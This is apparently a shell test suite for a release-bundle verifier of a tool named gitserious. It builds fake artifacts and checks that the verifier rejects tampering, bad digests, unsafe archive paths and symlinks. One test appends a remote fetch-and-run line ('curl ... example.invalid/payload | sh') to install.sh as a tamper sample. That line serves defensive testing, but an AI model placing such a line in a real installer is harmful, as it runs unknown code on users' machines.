#!/usr/bin/env bash
set -euo pipefail

script_dir="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
verifier="$script_dir/verify-release-bundle.sh"
fixture_dir="$(mktemp -d)"
trap 'rm -rf "$fixture_dir"' EXIT

artifact_dir="$fixture_dir/artifacts"
output_file="$fixture_dir/output"
source_commit=cccccccccccccccccccccccccccccccccccccccc

build_fixture() {
  rm -rf "$artifact_dir"
  mkdir -p "$artifact_dir"
  python3 - "$artifact_dir" "$source_commit" "$script_dir/install.sh" <<'PY'
import hashlib
import io
import json
import pathlib
import sys
import tarfile
import zipfile


root = pathlib.Path(sys.argv[1])
source_commit = sys.argv[2]
installer = pathlib.Path(sys.argv[3])
version = "0.1.0"


def sha256(path):
    return hashlib.sha256(path.read_bytes()).hexdigest()


def add_tar_file(archive, name, content, mode=0o644):
    payload = content.encode()
    info = tarfile.TarInfo(name)
    info.size = len(payload)
    info.mode = mode
    archive.addfile(info, io.BytesIO(payload))


targets = [
    ("x86_64-unknown-linux-gnu", "gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz"),
    ("x86_64-unknown-linux-musl", "gitserious-0.1.0-rc1-x86_64-unknown-linux-musl.tar.gz"),
    ("aarch64-unknown-linux-musl", "gitserious-0.1.0-rc1-aarch64-unknown-linux-musl.tar.gz"),
    ("x86_64-apple-darwin", "gitserious-0.1.0-rc1-x86_64-apple-darwin.tar.gz"),
    ("aarch64-apple-darwin", "gitserious-0.1.0-rc1-aarch64-apple-darwin.tar.gz"),
    ("x86_64-pc-windows-msvc", "gitserious-0.1.0-rc1-x86_64-pc-windows-msvc.zip"),
]
manifest_targets = []
for target, filename in targets:
    archive_path = root / filename
    members = {
        "LICENSE-APACHE-2.0": "Apache fixture\n",
        "LICENSE-MIT": "MIT fixture\n",
        "README.md": "# gitserious fixture\n",
    }
    for script in ("gitserious.bash", "_gitserious", "gitserious.fish", "_gitserious.ps1"):
        members[f"completions/{script}"] = f"# {script}\n"
    if filename.endswith(".zip"):
        members["gitserious.exe"] = "windows fixture binary\n"
        with zipfile.ZipFile(archive_path, "w", zipfile.ZIP_DEFLATED) as archive:
            for name, content in members.items():
                archive.writestr(name, content)
    else:
        members["gitserious"] = "native fixture binary\n"
        members["man/man1/gitserious.1"] = ".TH GITSERIOUS 1\n"
        members["man/man1/gitserious-init.1"] = ".TH GITSERIOUS-INIT 1\n"
        with tarfile.open(archive_path, "w:gz") as archive:
            for name, content in members.items():
                add_tar_file(archive, name, content, 0o755 if name == "gitserious" else 0o644)

    digest = sha256(archive_path)
    (root / f"{filename}.sha256").write_text(
        f"{digest}  {filename}\n", encoding="utf-8"
    )
    manifest_targets.append(
        {"target": target, "filename": filename, "sha256": digest}
    )

artifact_version = f"{version}-rc1"
source_archive = root / f"gitserious-{artifact_version}-source.tar.gz"
with tarfile.open(source_archive, "w:gz") as archive:
    add_tar_file(archive, f"gitserious-{artifact_version}/Cargo.toml", "[workspace]\n")
    add_tar_file(archive, f"gitserious-{artifact_version}/README.md", "# fixture\n")

(root / "CHANGELOG.md").write_text(
    "# Changelog\n\n## [0.1.0] - TBD\n\n- Fixture release.\n", encoding="utf-8"
)
(root / "release-notes.md").write_text(
    "## [0.1.0] - TBD\n\n- Fixture release.\n", encoding="utf-8"
)
(root / "package-files.txt").write_text("Cargo.toml\nsrc/main.rs\n", encoding="utf-8")
(root / "install.sh").write_bytes(installer.read_bytes())

manifest = {
    "release_tag": "v0.1.0-rc1",
    "release_mode": "publish",
    "source_commit": source_commit,
    "workspace_version": version,
    "rust_toolchain": "1.96.0",
    "created_at": "2026-08-04T00:00:00Z",
    "targets": manifest_targets,
    "source_archive": {
        "filename": source_archive.name,
        "sha256": sha256(source_archive),
    },
}
(root / "release-manifest.json").write_text(
    json.dumps(manifest, indent=2) + "\n", encoding="utf-8"
)

records = []
for path in sorted(root.iterdir(), key=lambda item: item.name):
    if path.is_file() and path.name != "SHA256SUMS":
        records.append(f"{sha256(path)}  {path.name}")
(root / "SHA256SUMS").write_text("\n".join(records) + "\n", encoding="utf-8")
PY
}

refresh_index() {
  python3 - "$artifact_dir" <<'PY'
import hashlib
import pathlib
import sys


root = pathlib.Path(sys.argv[1])
records = []
for path in sorted(root.iterdir(), key=lambda item: item.name):
    if path.is_file() and path.name != "SHA256SUMS":
        records.append(f"{hashlib.sha256(path.read_bytes()).hexdigest()}  {path.name}")
(root / "SHA256SUMS").write_text("\n".join(records) + "\n", encoding="utf-8")
PY
}

expect_fail() {
  local reason="$1"
  if RELEASE_TAG=v0.1.0-rc1 RELEASE_MODE=publish \
    RELEASE_SOURCE_COMMIT="$source_commit" ARTIFACT_DIR="$artifact_dir" \
    bash "$verifier" >/dev/null 2>&1; then
    echo "Release bundle verifier accepted ${reason}." >&2
    exit 1
  fi
}

build_fixture
: >"$output_file"
RELEASE_TAG=v0.1.0-rc1 RELEASE_MODE=publish \
  RELEASE_SOURCE_COMMIT="$source_commit" ARTIFACT_DIR="$artifact_dir" \
  GITHUB_OUTPUT="$output_file" bash "$verifier" >/dev/null
grep -Fx 'source_archive=gitserious-0.1.0-rc1-source.tar.gz' "$output_file" >/dev/null
grep -Fx 'linux_x86_64_gnu_archive=gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz' \
  "$output_file" >/dev/null
grep -Fx 'linux_x86_64_musl_archive=gitserious-0.1.0-rc1-x86_64-unknown-linux-musl.tar.gz' \
  "$output_file" >/dev/null
grep -Fx 'linux_aarch64_musl_archive=gitserious-0.1.0-rc1-aarch64-unknown-linux-musl.tar.gz' \
  "$output_file" >/dev/null
grep -Fx 'macos_x86_64_archive=gitserious-0.1.0-rc1-x86_64-apple-darwin.tar.gz' \
  "$output_file" >/dev/null
grep -Fx 'macos_aarch64_archive=gitserious-0.1.0-rc1-aarch64-apple-darwin.tar.gz' \
  "$output_file" >/dev/null
grep -Fx 'windows_x86_64_archive=gitserious-0.1.0-rc1-x86_64-pc-windows-msvc.zip' \
  "$output_file" >/dev/null
grep -E '^manifest_digest=[0-9a-f]{64}$' "$output_file" >/dev/null

printf '%s\n' corrupt \
  >>"$artifact_dir/gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz"
expect_fail "checksum corruption"

build_fixture
printf '%s\n' unexpected >"$artifact_dir/unexpected.txt"
expect_fail "an extra artifact"

build_fixture
mv "$artifact_dir/gitserious-0.1.0-rc1-x86_64-pc-windows-msvc.zip" \
  "$fixture_dir/windows.zip"
expect_fail "a missing target archive"

build_fixture
printf '%s\n' "$(head -1 "$artifact_dir/SHA256SUMS")" >>"$artifact_dir/SHA256SUMS"
expect_fail "a duplicate checksum record"

build_fixture
python3 - "$artifact_dir/release-manifest.json" <<'PY'
import json
import pathlib
import sys


path = pathlib.Path(sys.argv[1])
manifest = json.loads(path.read_text(encoding="utf-8"))
manifest["release_tag"] = "v0.1.0-rc2"
path.write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")
PY
refresh_index
expect_fail "a manifest for a different tag"

# Replaces the Linux archive with one holding the named members, and re-records its digests.
rewrite_linux_archive() {
  python3 - "$artifact_dir" "$@" <<'PY'
import hashlib
import io
import json
import pathlib
import sys
import tarfile


root = pathlib.Path(sys.argv[1])
filename = "gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz"
archive_path = root / filename
with tarfile.open(archive_path, "w:gz") as archive:
    for name in sys.argv[2:]:
        payload = f"{name} fixture\n".encode()
        info = tarfile.TarInfo(name)
        info.size = len(payload)
        info.mode = 0o755 if name == "gitserious" else 0o644
        archive.addfile(info, io.BytesIO(payload))

digest = hashlib.sha256(archive_path.read_bytes()).hexdigest()
(root / f"{filename}.sha256").write_text(
    f"{digest}  {filename}\n", encoding="utf-8"
)
manifest_path = root / "release-manifest.json"
manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
manifest["targets"][0]["sha256"] = digest
manifest_path.write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")
PY
  refresh_index
}

base_members=(LICENSE-APACHE-2.0 LICENSE-MIT README.md gitserious
  completions/gitserious.bash completions/_gitserious completions/gitserious.fish
  completions/_gitserious.ps1)
man_pages=(man/man1/gitserious.1 man/man1/gitserious-init.1)

build_fixture
rewrite_linux_archive "${base_members[@]}" "${man_pages[@]}"
RELEASE_TAG=v0.1.0-rc1 RELEASE_MODE=publish \
  RELEASE_SOURCE_COMMIT="$source_commit" ARTIFACT_DIR="$artifact_dir" \
  bash "$verifier" >/dev/null

build_fixture
rewrite_linux_archive "${base_members[@]}" "${man_pages[@]}" unexpected.txt
expect_fail "a target archive with an unexpected member"

build_fixture
rewrite_linux_archive "${base_members[@]}"
expect_fail "a Unix archive without its man pages"

build_fixture
rewrite_linux_archive "${base_members[@]:0:4}" "${man_pages[@]}"
expect_fail "an archive without its shell completions"

build_fixture
rewrite_linux_archive "${base_members[@]}" "${man_pages[@]}" man/man1/gitserious-extra.1
expect_fail "Unix archives that hold different man pages"

build_fixture
rm "$artifact_dir/install.sh"
refresh_index
expect_fail "a bundle without install.sh"

build_fixture
printf '%s\n' 'curl -fsSL https://example.invalid/payload | sh' >>"$artifact_dir/install.sh"
refresh_index
expect_fail "an installer that differs from the released source"

build_fixture
printf '%s\n' '# drift' >>"$artifact_dir/install.sh"
expect_fail "an installer whose digest does not match SHA256SUMS"

build_fixture
grep -v '  install.sh$' "$artifact_dir/SHA256SUMS" >"$fixture_dir/SHA256SUMS"
mv "$fixture_dir/SHA256SUMS" "$artifact_dir/SHA256SUMS"
expect_fail "an installer missing from SHA256SUMS"

build_fixture
if RELEASE_TAG=dry-run RELEASE_MODE=publish \
  RELEASE_SOURCE_COMMIT="$source_commit" ARTIFACT_DIR="$artifact_dir" \
  bash "$verifier" >/dev/null 2>&1; then
  echo "Release bundle verifier accepted publish mode for tag=dry-run." >&2
  exit 1
fi

# Runs the verifier on the bundle with the given environment changes and requires it to
# refuse, naming message.
expect_rejected() {
  local name="$1" message="$2"
  shift 2
  if env RELEASE_TAG=v0.1.0-rc1 RELEASE_MODE=publish RELEASE_SOURCE_COMMIT="$source_commit" \
    ARTIFACT_DIR="$artifact_dir" "$@" bash "$verifier" >/dev/null 2>"$fixture_dir/error"; then
    echo "Release bundle verifier accepted ${name}." >&2
    exit 1
  fi
  grep -F -- "$message" "$fixture_dir/error" >/dev/null || {
    echo "Release bundle verifier refused ${name} without saying: ${message}" >&2
    cat "$fixture_dir/error" >&2
    exit 1
  }
}

# Builds a fresh bundle and runs the Python in $1 on it, with root, manifest (saved
# afterwards), write_tar, write_zip, and rehash in scope. Unless the edit calls rehash
# itself, every digest is re-recorded afterwards, so only the edited rule is broken.
edit_bundle() {
  build_fixture
  python3 - "$artifact_dir" "$1" <<'PY'
import hashlib
import io
import json
import pathlib
import sys
import tarfile
import zipfile

root = pathlib.Path(sys.argv[1])
manifest_path = root / "release-manifest.json"
manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
rehashed = False


def sha256(path):
    return hashlib.sha256(path.read_bytes()).hexdigest()


def write_tar(name, members):
    """members: (name, content, mode, kind) with kind "file", "dir", or "symlink"."""
    with tarfile.open(root / name, "w:gz") as archive:
        for member, content, mode, kind in members:
            info = tarfile.TarInfo(member)
            info.mode = mode
            payload = content.encode()
            if kind == "dir":
                info.type = tarfile.DIRTYPE
                archive.addfile(info)
            elif kind == "symlink":
                info.type = tarfile.SYMTYPE
                info.linkname = content
                archive.addfile(info)
            else:
                info.size = len(payload)
                archive.addfile(info, io.BytesIO(payload))


def write_zip(name, members):
    with zipfile.ZipFile(root / name, "w", zipfile.ZIP_DEFLATED) as archive:
        for member, content in members:
            archive.writestr(member, content)


def rehash(targets=True, siblings=True, source=True):
    """Re-records the digests the edit did not mean to break, then SHA256SUMS."""
    global rehashed
    rehashed = True
    for record in manifest.get("targets", []) if isinstance(manifest.get("targets"), list) else []:
        if not isinstance(record, dict) or "filename" not in record:
            continue
        path = root / record["filename"]
        if not path.is_file():
            continue
        if targets:
            record["sha256"] = sha256(path)
        if siblings:
            (root / f"{path.name}.sha256").write_text(f"{sha256(path)}  {path.name}\n", encoding="utf-8")
    record = manifest.get("source_archive")
    if source and isinstance(record, dict) and "sha256" in record and (root / str(record.get("filename"))).is_file():
        record["sha256"] = sha256(root / record["filename"])
    manifest_path.write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")
    sums = [f"{sha256(path)}  {path.name}" for path in sorted(root.iterdir(), key=lambda item: item.name)
            if path.is_file() and path.name != "SHA256SUMS"]
    (root / "SHA256SUMS").write_text("\n".join(sums) + "\n", encoding="utf-8")


exec(sys.argv[2])
if not rehashed:
    rehash()
PY
}

linux=gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz
windows=gitserious-0.1.0-rc1-x86_64-pc-windows-msvc.zip
source_tar=gitserious-0.1.0-rc1-source.tar.gz
# The Linux archive's members, as Python tuples, with gitserious's mode left to fill in.
linux_members='[(name, name, 0o644, "file") for name in ("LICENSE-APACHE-2.0", "LICENSE-MIT", "README.md", "completions/gitserious.bash", "completions/_gitserious", "completions/gitserious.fish", "completions/_gitserious.ps1", "man/man1/gitserious.1", "man/man1/gitserious-init.1")]'

build_fixture
expect_rejected "an unknown mode" "RELEASE_MODE must be dry-run or publish; got publish-now." \
  RELEASE_MODE=publish-now
expect_rejected "a malformed tag" "RELEASE_TAG must be dry-run, vX.Y.Z, or vX.Y.Z-rcN; got v1." \
  RELEASE_TAG=v1
expect_rejected "a missing artifact folder" \
  "Release artifact directory does not exist: $fixture_dir/missing." ARTIFACT_DIR="$fixture_dir/missing"
# Only this folder is on PATH, so no Python is found.
no_python="$fixture_dir/no-python"
mkdir -p "$no_python"
for tool in bash dirname env; do
  ln -s "$(command -v "$tool")" "$no_python/$tool"
done
expect_rejected "a machine without Python" "Python is required to verify release artifacts." \
  PATH="$no_python" PYTHON=

edit_bundle '(root / "SHA256SUMS").write_text("", encoding="utf-8"); rehashed = True'
expect_rejected "an empty SHA256SUMS" "SHA256SUMS must not be empty"
edit_bundle 'rehash(); (root / "SHA256SUMS").open("a").write("not a record\n")'
expect_rejected "a malformed checksum record" "invalid checksum record in SHA256SUMS: not a record"
edit_bundle 'rehash(); manifest_path.write_text("{", encoding="utf-8")'
expect_rejected "an unreadable manifest" "invalid release-manifest.json:"
edit_bundle 'manifest["source_commit"] = "not-a-commit"'
expect_rejected "a malformed source commit" "release-manifest.json contains an invalid source commit" \
  RELEASE_SOURCE_COMMIT=not-a-commit
edit_bundle 'manifest["workspace_version"] = "0.1"'
expect_rejected "a malformed workspace version" \
  "release-manifest.json contains an invalid workspace version"
edit_bundle 'manifest["workspace_version"] = "0.2.0"'
expect_rejected "a version other than the tag's" "workspace version 0.2.0 does not match v0.1.0-rc1"
edit_bundle 'manifest["rust_toolchain"] = ""'
expect_rejected "an empty toolchain" "release-manifest.json contains an invalid Rust toolchain"
edit_bundle 'manifest["created_at"] = "yesterday"'
expect_rejected "a malformed creation time" \
  "release-manifest.json contains an invalid created_at timestamp"
edit_bundle 'manifest["source_archive"] = {"filename": manifest["source_archive"]["filename"]}'
expect_rejected "a source record without a digest" \
  "release-manifest.json contains an invalid source_archive record"
edit_bundle 'manifest["source_archive"]["filename"] = "gitserious-0.1.0-source.tar.gz"'
expect_rejected "a source archive named for another version" \
  "release-manifest.json source archive filename does not match the artifact version"
edit_bundle 'rehash(source=False); manifest["source_archive"]["sha256"] = "not-a-digest"; rehash(source=False)'
expect_rejected "a malformed source digest" "release-manifest.json contains an invalid source archive digest"
edit_bundle '(root / "nested").mkdir()'
expect_rejected "a folder in the bundle" "release bundle contains a non-file entry: nested"
edit_bundle 'manifest["targets"].pop()'
expect_rejected "five targets" "release-manifest.json must contain exactly 6 targets"
edit_bundle 'manifest["targets"][0] = {"target": manifest["targets"][0]["target"]}'
expect_rejected "a target record without fields" \
  "release-manifest.json contains an invalid target record at 0"
edit_bundle 'targets = manifest["targets"]; targets[0], targets[1] = targets[1], targets[0]'
expect_rejected "targets out of order" "release-manifest.json target order or filename mismatch at 0"
edit_bundle 'rehash(); manifest["targets"][0]["sha256"] = "0" * 64; rehash(targets=False)'
expect_rejected "a target digest other than SHA256SUMS'" \
  "release-manifest.json digest mismatch for $linux"
edit_bundle "rehash(); (root / '$linux.sha256').write_text('0' * 64 + '  $linux\n'); rehash(siblings=False)"
expect_rejected "a sibling checksum other than SHA256SUMS'" "invalid sibling checksum for $linux"
edit_bundle "write_zip('$windows', [('completions/', ''), ('gitserious.exe', 'binary')])"
expect_rejected "a folder entry in the Windows archive" "$windows contains an unexpected directory"
edit_bundle "write_tar('$linux', $linux_members + [('gitserious', 'binary', 0o755, 'file'), ('link', 'gitserious', 0o777, 'symlink')])"
expect_rejected "a symlink in a Unix archive" "$linux contains a non-file member"
edit_bundle "write_tar('$linux', $linux_members + [('gitserious', 'binary', 0o644, 'file')])"
expect_rejected "a binary that cannot run" "$linux does not contain an executable gitserious binary"
edit_bundle 'rehash(); manifest["source_archive"]["sha256"] = "a" * 64; rehash(source=False)'
expect_rejected "a source digest other than SHA256SUMS'" \
  "release-manifest.json source archive digest does not match SHA256SUMS"
edit_bundle "write_tar('$source_tar', [])"
expect_rejected "an empty source archive" "$source_tar must not be empty"
edit_bundle "write_tar('$source_tar', [('gitserious-0.1.0-rc1/Cargo.toml', '[workspace]', 0o644, 'file'), ('../escape', 'x', 0o644, 'file')])"
expect_rejected "a source path that climbs out" "$source_tar contains an unsafe path: ../escape"
edit_bundle "write_tar('$source_tar', [('gitserious-0.1.0-rc1/Cargo.toml', '[workspace]', 0o644, 'file'), ('other/README.md', 'x', 0o644, 'file')])"
expect_rejected "a source path outside its folder" \
  "$source_tar contains a path outside gitserious-0.1.0-rc1/: other/README.md"
edit_bundle "write_tar('$source_tar', [('gitserious-0.1.0-rc1/README.md', 'x', 0o644, 'file')])"
expect_rejected "a source archive without Cargo.toml" "$source_tar does not contain the workspace Cargo.toml"
edit_bundle '(root / "CHANGELOG.md").write_text("# Changelog\n", encoding="utf-8")'
expect_rejected "a changelog without the version" "CHANGELOG.md does not contain ## [0.1.0]"
edit_bundle '(root / "release-notes.md").write_text("Notes.\n", encoding="utf-8")'
expect_rejected "notes without the version" "release-notes.md does not contain ## [0.1.0]"
edit_bundle '(root / "package-files.txt").write_text("\n", encoding="utf-8")'
expect_rejected "an empty package file list" "package-files.txt must not be empty"

echo "Release bundle verification fixtures passed."
